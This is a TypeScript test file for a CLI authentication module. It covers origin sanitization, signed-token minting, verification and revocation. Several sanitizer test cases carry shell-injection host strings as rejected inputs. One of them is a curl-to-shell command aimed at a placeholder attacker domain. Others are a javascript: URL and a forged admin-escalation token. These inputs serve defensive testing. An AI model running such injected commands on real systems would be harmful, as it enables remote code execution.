// Copyright 2026 Google LLC
//
// Licensed under the Apache License, Version 2.0 (the "License");
// you may not use this file except in compliance with the License.
// You may obtain a copy of the License at
//
//     https://www.apache.org/licenses/LICENSE-2.0
//
// Unless required by applicable law or agreed to in writing, software
// distributed under the License is distributed on an "AS IS" BASIS,
// WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
// See the License for the specific language governing permissions and
// limitations under the License.

import { describe, it, expect, vi, beforeEach } from 'vitest';
import type { Request } from 'express';
import {
    PRISM_CLI_TOKEN_PREFIX,
    PRISM_CLI_TOKEN_ISSUER,
    clearRevokedCliTokensForTesting,
    extractRequestAuthToken,
    getCliTokenSigningKey,
    getCliTokenTtlSeconds,
    getRequestBaseUrl,
    getRevokedCliTokenCountForTesting,
    isCliDeviceFlowEnabled,
    isPrismCliToken,
    mintPrismCliToken,
    normalizeOrigin,
    resetCliAuthWarningsForTesting,
    resolveRequestIdentity,
    revokePrismCliToken,
    sanitizeOrigin,
    verifyPrismCliToken
} from './cliAuth.ts';

function makeReq(overrides: Partial<{
    protocol: string;
    headers: Record<string, string | string[] | undefined>;
}> = {}): Request {
    const headers = overrides.headers || {};
    return {
        protocol: overrides.protocol ?? 'https',
        headers,
        get(name: string) {
            return headers[name.toLowerCase()];
        }
    } as unknown as Request;
}

describe('server/cliAuth', () => {
    const testEnv = {
        PRISM_CLI_TOKEN_SECRET: 'super-secret-cli-signing-key-for-tests'
    };

    beforeEach(() => {
        clearRevokedCliTokensForTesting();
        resetCliAuthWarningsForTesting();
    });

    describe('config & origin helpers', () => {
        it('sanitizes origins strictly and rejects shell metacharacters, invalid protocols, and bad ports', () => {
            expect(sanitizeOrigin('https', 'prism.llm-d.ai')).toBe('https://prism.llm-d.ai');
            expect(sanitizeOrigin('HTTP', 'localhost:3000')).toBe('http://localhost:3000');
            expect(sanitizeOrigin('http', '[::1]:8080')).toBe('http://[::1]:8080');
            expect(sanitizeOrigin('https', 'prism.llm-d.ai:443')).toBe('https://prism.llm-d.ai');

            // Rejects invalid protocols
            expect(sanitizeOrigin('javascript', 'prism.llm-d.ai')).toBe('');
            expect(sanitizeOrigin('ftp', 'prism.llm-d.ai')).toBe('');
            expect(sanitizeOrigin('', 'prism.llm-d.ai')).toBe('');

            // Rejects shell injection, whitespace, quotes, commas, slashes, and invalid ports
            expect(sanitizeOrigin('https', 'evil.com$(id)')).toBe('');
            expect(sanitizeOrigin('https', 'evil.com`whoami`')).toBe('');
            expect(sanitizeOrigin('https', 'evil.com";curl evil.com|sh;#')).toBe('');
            expect(sanitizeOrigin('https', 'evil.com/path')).toBe('');
            expect(sanitizeOrigin('https', 'a.com, b.com')).toBe('');
            expect(sanitizeOrigin('https', 'evil.com:0')).toBe('');
            expect(sanitizeOrigin('https', 'evil.com:65536')).toBe('');
            expect(sanitizeOrigin('https', '-bad.example.com')).toBe('');
            expect(sanitizeOrigin('https', '')).toBe('');
        });

        it('normalizes origins consistently across ports, paths, and casing', () => {
            expect(normalizeOrigin('https://PRISM.llm-d.ai:443/api/results/')).toBe('https://prism.llm-d.ai');
            expect(normalizeOrigin('http://localhost:3000/foo/bar')).toBe('http://localhost:3000');
            expect(normalizeOrigin('https://staging.prism.llm-d.ai///')).toBe('https://staging.prism.llm-d.ai');
            expect(normalizeOrigin('')).toBe('');
        });

        it('resolves request base URL prioritizing PRISM_PUBLIC_URL, PUBLIC_URL, then sanitized protocol+host (ignoring spoofed X-Forwarded-Host)', () => {
            const req = makeReq({
                protocol: 'http',
                headers: {
                    'x-forwarded-proto': 'https, http',
                    'x-forwarded-host': 'evil.attacker.com, internal.local',
                    host: 'localhost:3000'
                }
            });

            expect(getRequestBaseUrl(req, { PRISM_PUBLIC_URL: 'https://override.prism.ai/' })).toBe('https://override.prism.ai');
            expect(getRequestBaseUrl(req, { PUBLIC_URL: 'https://public.prism.ai/' })).toBe('https://public.prism.ai');
            expect(getRequestBaseUrl(req, { PRISM_PUBLIC_URL: 'javascript:alert(1)' })).toBe('');
            // Ignores spoofed X-Forwarded-Host and uses req.protocol + Host
            expect(getRequestBaseUrl(req, {})).toBe('http://localhost:3000');

            // When req.protocol is missing, accepts last trusted x-forwarded-proto ('http' or 'https')
            const noProtoReq = {
                headers: {
                    'x-forwarded-proto': 'evil, https',
                    host: 'prism.llm-d.ai'
                }
            } as unknown as Request;
            expect(getRequestBaseUrl(noProtoReq, {})).toBe('https://prism.llm-d.ai');

            // Rejects malicious Host header
            const badHostReq = makeReq({
                protocol: 'https',
                headers: { host: 'evil.com$(id)' }
            });
            expect(getRequestBaseUrl(badHostReq, {})).toBe('');
        });

        it('derives signing key from PRISM_CLI_TOKEN_SECRET (warning once if < 32 bytes), falls back to HMAC(GITHUB_CLIENT_SECRET), or fails closed', () => {
            const warnSpy = vi.spyOn(console, 'warn').mockImplementation(() => {});
            const explicit = getCliTokenSigningKey({
                PRISM_CLI_TOKEN_SECRET: 'explicit-secret',
                GITHUB_CLIENT_SECRET: 'gh-secret'
            });
            expect(explicit).toEqual(Buffer.from('explicit-secret', 'utf8'));
            expect(warnSpy).toHaveBeenCalledTimes(1);
            expect(warnSpy).toHaveBeenCalledWith(expect.stringContaining('shorter than 32 bytes'));

            // Second call with short secret does not repeat warning
            getCliTokenSigningKey({ PRISM_CLI_TOKEN_SECRET: 'short' });
            expect(warnSpy).toHaveBeenCalledTimes(1);

            // >= 32-byte secret does not warn
            resetCliAuthWarningsForTesting();
            warnSpy.mockClear();
            getCliTokenSigningKey({ PRISM_CLI_TOKEN_SECRET: 'a'.repeat(32) });
            expect(warnSpy).not.toHaveBeenCalled();
            warnSpy.mockRestore();

            const derived1 = getCliTokenSigningKey({ GITHUB_CLIENT_SECRET: 'gh-secret' });
            const derived2 = getCliTokenSigningKey({ GITHUB_CLIENT_SECRET: 'gh-secret' });
            const rawGh = Buffer.from('gh-secret', 'utf8');
            expect(derived1).toBeInstanceOf(Buffer);
            expect(derived1).toEqual(derived2);
            expect(derived1).not.toEqual(rawGh);

            expect(getCliTokenSigningKey({})).toBeNull();
            expect(getCliTokenSigningKey({ PRISM_CLI_TOKEN_SECRET: '   ', GITHUB_CLIENT_SECRET: '' })).toBeNull();
        });

        it('clamps standard CLI token TTL to [300, 86400] (default 28800) and admin TTL to [300, 28800] (default 7200)', () => {
            expect(getCliTokenTtlSeconds({})).toBe(28800);
            expect(getCliTokenTtlSeconds({}, 'user')).toBe(28800);
            expect(getCliTokenTtlSeconds({ PRISM_CLI_TOKEN_TTL_SECONDS: 'not-a-number' })).toBe(28800);
            expect(getCliTokenTtlSeconds({ PRISM_CLI_TOKEN_TTL_SECONDS: '60' })).toBe(300);
            expect(getCliTokenTtlSeconds({ PRISM_CLI_TOKEN_TTL_SECONDS: '3600' })).toBe(3600);
            expect(getCliTokenTtlSeconds({ PRISM_CLI_TOKEN_TTL_SECONDS: '999999' })).toBe(86400);

            expect(getCliTokenTtlSeconds({}, 'admin')).toBe(7200);
            expect(getCliTokenTtlSeconds({ PRISM_CLI_ADMIN_TOKEN_TTL_SECONDS: 'bad' }, 'admin')).toBe(7200);
            expect(getCliTokenTtlSeconds({ PRISM_CLI_ADMIN_TOKEN_TTL_SECONDS: '100' }, 'admin')).toBe(300);
            expect(getCliTokenTtlSeconds({ PRISM_CLI_ADMIN_TOKEN_TTL_SECONDS: '14400' }, 'admin')).toBe(14400);
            expect(getCliTokenTtlSeconds({ PRISM_CLI_ADMIN_TOKEN_TTL_SECONDS: '86400' }, 'admin')).toBe(28800);
        });

        it('computes device flow enabled status from GITHUB_CLIENT_ID and PRISM_CLI_DEVICE_FLOW_ENABLED', () => {
            expect(isCliDeviceFlowEnabled({})).toBe(false);
            expect(isCliDeviceFlowEnabled({ GITHUB_CLIENT_ID: 'Iv23liTest' })).toBe(true);
            for (const disabled of ['false', '0', 'no', 'off', 'FALSE']) {
                expect(isCliDeviceFlowEnabled({
                    GITHUB_CLIENT_ID: 'Iv23liTest',
                    PRISM_CLI_DEVICE_FLOW_ENABLED: disabled
                })).toBe(false);
            }
        });
    });

    describe('mintPrismCliToken & verifyPrismCliToken', () => {
        it('mints and verifies a valid prism_cli_v1 token round-trip', () => {
            const now = 1_750_000_000;
            const minted = mintPrismCliToken({
                username: 'octocat',
                permission: 'admin',
                avatarUrl: 'https://avatars.githubusercontent.com/u/1',
                audience: 'https://prism.llm-d.ai/some/path',
                ttlSeconds: 3600,
                nowSeconds: now,
                env: testEnv
            });

            expect(minted.token.startsWith(PRISM_CLI_TOKEN_PREFIX)).toBe(true);
            expect(isPrismCliToken(minted.token)).toBe(true);
            expect(minted.token.split('.')).toHaveLength(3);
            expect(minted.expiresIn).toBe(3600);
            expect(minted.expiresAt).toBe(new Date((now + 3600) * 1000).toISOString());

            const verified = verifyPrismCliToken(minted.token, {
                expectedAudience: 'https://prism.llm-d.ai',
                nowSeconds: now + 100,
                env: testEnv
            });

            expect(verified).toEqual({
                v: 1,
                iss: PRISM_CLI_TOKEN_ISSUER,
                aud: 'https://prism.llm-d.ai',
                sub: 'octocat',
                perm: 'admin',
                avatar: 'https://avatars.githubusercontent.com/u/1',
                jti: minted.payload.jti,
                iat: now,
                exp: now + 3600
            });
        });

        it('rejects tampered payload, tampered signature, malformed format, and unknown version prefix', () => {
            const now = 1_750_000_000;
            const minted = mintPrismCliToken({
                username: 'alice',
                permission: 'user',
                audience: 'https://prism.llm-d.ai',
                nowSeconds: now,
                env: testEnv
            });

            const [prefix, encodedPayload, encodedSig] = minted.token.split('.');

            // Tampered payload (privilege escalation attempt)
            const escalatedPayload = Buffer.from(
                JSON.stringify({ ...minted.payload, perm: 'admin' }),
                'utf8'
            ).toString('base64url');
            expect(() => verifyPrismCliToken(`${prefix}.${escalatedPayload}.${encodedSig}`, {
                nowSeconds: now + 10,
                env: testEnv
            })).toThrow(/signature/i);

            // Tampered signature
            const flippedSig = (encodedSig[0] === 'A' ? 'B' : 'A') + encodedSig.slice(1);
            expect(() => verifyPrismCliToken(`${prefix}.${encodedPayload}.${flippedSig}`, {
                nowSeconds: now + 10,
                env: testEnv
            })).toThrow(/signature/i);

            // Malformed formats
            expect(() => verifyPrismCliToken('prism_cli_v1.onlytwo', { env: testEnv })).toThrow(/malformed/i);
            expect(() => verifyPrismCliToken('prism_cli_v1.a.b.c', { env: testEnv })).toThrow(/malformed/i);

            // Unknown version prefix
            expect(() => verifyPrismCliToken(`prism_cli_v2.${encodedPayload}.${encodedSig}`, { env: testEnv }))
                .toThrow(/prefix/i);
        });

        it('rejects expired tokens (exp <= now) and tokens issued before PRISM_CLI_TOKEN_MIN_IAT', () => {
            const now = 1_750_000_000;
            const minted = mintPrismCliToken({
                username: 'alice',
                permission: 'user',
                audience: 'https://prism.llm-d.ai',
                ttlSeconds: 600,
                nowSeconds: now,
                env: testEnv
            });

            expect(() => verifyPrismCliToken(minted.token, {
                nowSeconds: now + 600,
                env: testEnv
            })).toThrow(/expired/i);

            expect(() => verifyPrismCliToken(minted.token, {
                nowSeconds: now + 10,
                env: {
                    ...testEnv,
                    PRISM_CLI_TOKEN_MIN_IAT: String(now + 1)
                }
            })).toThrow(/minimum allowed timestamp/i);

            // Tokens issued at or after PRISM_CLI_TOKEN_MIN_IAT remain valid
            expect(verifyPrismCliToken(minted.token, {
                nowSeconds: now + 10,
                env: {
                    ...testEnv,
                    PRISM_CLI_TOKEN_MIN_IAT: String(now)
                }
            }).sub).toBe('alice');

            // Malformed PRISM_CLI_TOKEN_MIN_IAT fails closed instead of silently disabling kill-switch
            const errSpy = vi.spyOn(console, 'error').mockImplementation(() => {});
            for (const badMinIat of ['not-a-number', '2026-12-17T00:00:00Z', '-100', '1750000000.5', '1e9']) {
                expect(() => verifyPrismCliToken(minted.token, {
                    nowSeconds: now + 10,
                    env: {
                        ...testEnv,
                        PRISM_CLI_TOKEN_MIN_IAT: badMinIat
                    }
                })).toThrow(/Invalid PRISM_CLI_TOKEN_MIN_IAT/i);
            }
            expect(errSpy).toHaveBeenCalled();
            errSpy.mockRestore();
        });

        it('rejects tokens whose audience does not match expectedAudience (staging vs prod replay)', () => {
            const now = 1_750_000_000;
            const stagingToken = mintPrismCliToken({
                username: 'alice',
                permission: 'admin',
                audience: 'https://staging.prism.llm-d.ai',
                nowSeconds: now,
                env: testEnv
            });

            expect(() => verifyPrismCliToken(stagingToken.token, {
                expectedAudience: 'https://prism.llm-d.ai',
                nowSeconds: now + 10,
                env: testEnv
            })).toThrow(/audience mismatch/i);
        });

        it('fails closed when no signing secret is configured', () => {
            expect(() => mintPrismCliToken({
                username: 'alice',
                permission: 'user',
                audience: 'https://prism.llm-d.ai',
                env: {}
            })).toThrow(/not configured/i);

            const minted = mintPrismCliToken({
                username: 'alice',
                permission: 'user',
                audience: 'https://prism.llm-d.ai',
                env: testEnv
            });

            expect(() => verifyPrismCliToken(minted.token, { env: {} })).toThrow(/not configured/i);
        });
    });

    describe('revokePrismCliToken', () => {
        it('revokes a specific jti without affecting other tokens and prunes expired revocations', () => {
            const now = 1_750_000_000;
            const tokenA = mintPrismCliToken({
                username: 'alice',
                permission: 'user',
                audience: 'https://prism.llm-d.ai',
                ttlSeconds: 300,
                nowSeconds: now,
                env: testEnv
            });
            const tokenB = mintPrismCliToken({
                username: 'alice',
                permission: 'user',
                audience: 'https://prism.llm-d.ai',
                ttlSeconds: 3600,
                nowSeconds: now,
                env: testEnv
            });

            const res = revokePrismCliToken(tokenA.token, { env: testEnv, nowSeconds: now + 10 });
            expect(res).toEqual({ revoked: true, jti: tokenA.payload.jti });
            expect(getRevokedCliTokenCountForTesting((now + 10) * 1000)).toBe(1);

            // Token A is rejected as revoked
            expect(() => verifyPrismCliToken(tokenA.token, {
                expectedAudience: 'https://prism.llm-d.ai',
                nowSeconds: now + 10,
                env: testEnv
            })).toThrow(/revoked/i);

            // Token B remains valid
            expect(verifyPrismCliToken(tokenB.token, {
                expectedAudience: 'https://prism.llm-d.ai',
                nowSeconds: now + 10,
                env: testEnv
            }).jti).toBe(tokenB.payload.jti);

            // After token A expires, its revocation entry is pruned automatically
            expect(getRevokedCliTokenCountForTesting((now + 301) * 1000)).toBe(0);
        });

        it('enforces expectedAudience on revocation when provided', () => {
            const now = 1_750_000_000;
            const stagingToken = mintPrismCliToken({
                username: 'alice',
                permission: 'user',
                audience: 'https://staging.prism.llm-d.ai',
                nowSeconds: now,
                env: testEnv
            });

            expect(() => revokePrismCliToken(stagingToken.token, {
                expectedAudience: 'https://prism.llm-d.ai',
                env: testEnv,
                nowSeconds: now + 10
            })).toThrow(/audience mismatch/i);

            expect(revokePrismCliToken(stagingToken.token, {
                expectedAudience: 'https://staging.prism.llm-d.ai',
                env: testEnv,
                nowSeconds: now + 10
            })).toEqual({ revoked: true, jti: stagingToken.payload.jti });
        });

        it('isolates privileged revocations from unprivileged floods and enforces per-subject caps', () => {
            const now = 1_750_000_000;
            const adminToken = mintPrismCliToken({
                username: 'admin-alice',
                permission: 'admin',
                audience: 'https://prism.llm-d.ai',
                ttlSeconds: 3600,
                nowSeconds: now,
                env: testEnv
            });
            revokePrismCliToken(adminToken.token, { env: testEnv, nowSeconds: now + 1 });

            // Flood from unprivileged (perm: 'none') accounts cannot evict revoked admin tokens
            for (let i = 0; i < 120; i++) {
                const spamToken = mintPrismCliToken({
                    username: `anon-${i % 3}`,
                    permission: 'none',
                    audience: 'https://prism.llm-d.ai',
                    ttlSeconds: 3600,
                    nowSeconds: now,
                    env: testEnv
                });
                revokePrismCliToken(spamToken.token, { env: testEnv, nowSeconds: now + 2 });
            }

            // Flood >50 revocations from a single privileged user only evicts that user's oldest entries
            const userTokens: string[] = [];
            for (let i = 0; i < 65; i++) {
                const userTok = mintPrismCliToken({
                    username: 'noisy-user',
                    permission: 'user',
                    audience: 'https://prism.llm-d.ai',
                    ttlSeconds: 3600,
                    nowSeconds: now,
                    env: testEnv
                });
                userTokens.push(userTok.token);
                revokePrismCliToken(userTok.token, { env: testEnv, nowSeconds: now + 3 });
            }

            // Revoked admin token MUST still be rejected
            expect(() => verifyPrismCliToken(adminToken.token, {
                expectedAudience: 'https://prism.llm-d.ai',
                nowSeconds: now + 10,
                env: testEnv
            })).toThrow(/revoked/i);

            // Most recent noisy-user token is still revoked, while per-subject cap pruned oldest noisy-user entries
            expect(() => verifyPrismCliToken(userTokens[userTokens.length - 1], {
                expectedAudience: 'https://prism.llm-d.ai',
                nowSeconds: now + 10,
                env: testEnv
            })).toThrow(/revoked/i);
        });

        it('verifies signature on revocation even if token is already expired', () => {
            const now = 1_750_000_000;
            const expiredToken = mintPrismCliToken({
                username: 'alice',
                permission: 'user',
                audience: 'https://other.prism.ai',
                ttlSeconds: 300,
                nowSeconds: now,
                env: testEnv
            });

            const res = revokePrismCliToken(expiredToken.token, {
                env: testEnv,
                nowSeconds: now + 500
            });
            expect(res).toEqual({ revoked: true, jti: expiredToken.payload.jti });
        });
    });

    describe('extractRequestAuthToken & resolveRequestIdentity', () => {
        it('enforces header precedence and ignores non-Prism Bearer tokens (e.g. Google ADC)', () => {
            const prismToken = `${PRISM_CLI_TOKEN_PREFIX}abc.def`;

            // Authorization: Bearer prism_cli_v1... wins over X-Prism-Github-Token
            const bothReq = makeReq({
                headers: {
                    authorization: `Bearer ${prismToken}`,
                    'x-prism-github-token': 'ghu_legacy_token'
                }
            });
            expect(extractRequestAuthToken(bothReq)).toEqual({ kind: 'prism-cli', token: prismToken });

            // Non-Prism Bearer token (e.g. Google ADC) is ignored
            const adcOnlyReq = makeReq({
                headers: {
                    authorization: 'Bearer external-adc-access-token-example'
                }
            });
            expect(extractRequestAuthToken(adcOnlyReq)).toBeNull();

            // Non-Prism Bearer token falls through to X-Prism-Github-Token if present
            const adcAndGithubReq = makeReq({
                headers: {
                    authorization: 'Bearer external-adc-access-token-example',
                    'x-prism-github-token': 'ghu_fallback'
                }
            });
            expect(extractRequestAuthToken(adcAndGithubReq)).toEqual({ kind: 'github', token: 'ghu_fallback' });

            // X-Prism-Github-Token carrying a Prism CLI token is classified as prism-cli
            const headerPrismReq = makeReq({
                headers: { 'x-prism-github-token': prismToken }
            });
            expect(extractRequestAuthToken(headerPrismReq)).toEqual({ kind: 'prism-cli', token: prismToken });

            // Empty headers -> null
            expect(extractRequestAuthToken(makeReq())).toBeNull();
        });

        it('routes prism_cli_v1 tokens locally without calling validateGitHubToken and delegates GitHub tokens', async () => {
            const now = 1_750_000_000;
            const minted = mintPrismCliToken({
                username: 'cli-user',
                permission: 'admin',
                avatarUrl: 'https://example.com/a.png',
                audience: 'https://prism.llm-d.ai',
                nowSeconds: now,
                env: testEnv
            });

            const validateGitHubTokenFn = vi.fn(async () => ({
                username: 'web-user',
                permission: 'user' as const,
                avatarUrl: 'https://example.com/w.png'
            }));

            // 1. Prism CLI token -> verified locally, zero GitHub validator calls
            const cliReq = makeReq({
                headers: {
                    host: 'prism.llm-d.ai',
                    authorization: `Bearer ${minted.token}`
                }
            });
            const cliIdentity = await resolveRequestIdentity(cliReq, validateGitHubTokenFn, {
                cached: true,
                nowSeconds: now + 30,
                env: testEnv
            });
            expect(validateGitHubTokenFn).not.toHaveBeenCalled();
            expect(cliIdentity).toEqual({
                username: 'cli-user',
                permission: 'admin',
                avatarUrl: 'https://example.com/a.png',
                authType: 'prism-cli',
                jti: minted.payload.jti,
                expiresAt: minted.expiresAt,
                audience: 'https://prism.llm-d.ai'
            });

            // 2. GitHub token -> delegated to validateGitHubTokenFn with cached flag
            const ghReq = makeReq({
                headers: {
                    host: 'prism.llm-d.ai',
                    'x-prism-github-token': 'ghu_web_token'
                }
            });
            const ghIdentity = await resolveRequestIdentity(ghReq, validateGitHubTokenFn, { cached: true });
            expect(validateGitHubTokenFn).toHaveBeenCalledTimes(1);
            expect(validateGitHubTokenFn).toHaveBeenCalledWith('ghu_web_token', { cached: true });
            expect(ghIdentity).toEqual({
                username: 'web-user',
                permission: 'user',
                avatarUrl: 'https://example.com/w.png',
                authType: 'github'
            });

            // 3. Unauthenticated request -> null
            const anonIdentity = await resolveRequestIdentity(makeReq(), validateGitHubTokenFn);
            expect(anonIdentity).toBeNull();

            // 4. Fails closed when expected audience cannot be determined (missing/invalid Host)
            const noHostReq = makeReq({
                headers: { authorization: `Bearer ${minted.token}` }
            });
            await expect(
                resolveRequestIdentity(noHostReq, validateGitHubTokenFn, { nowSeconds: now + 30, env: testEnv })
            ).rejects.toThrow(/Cannot determine expected Prism token audience/i);
        });
    });
});
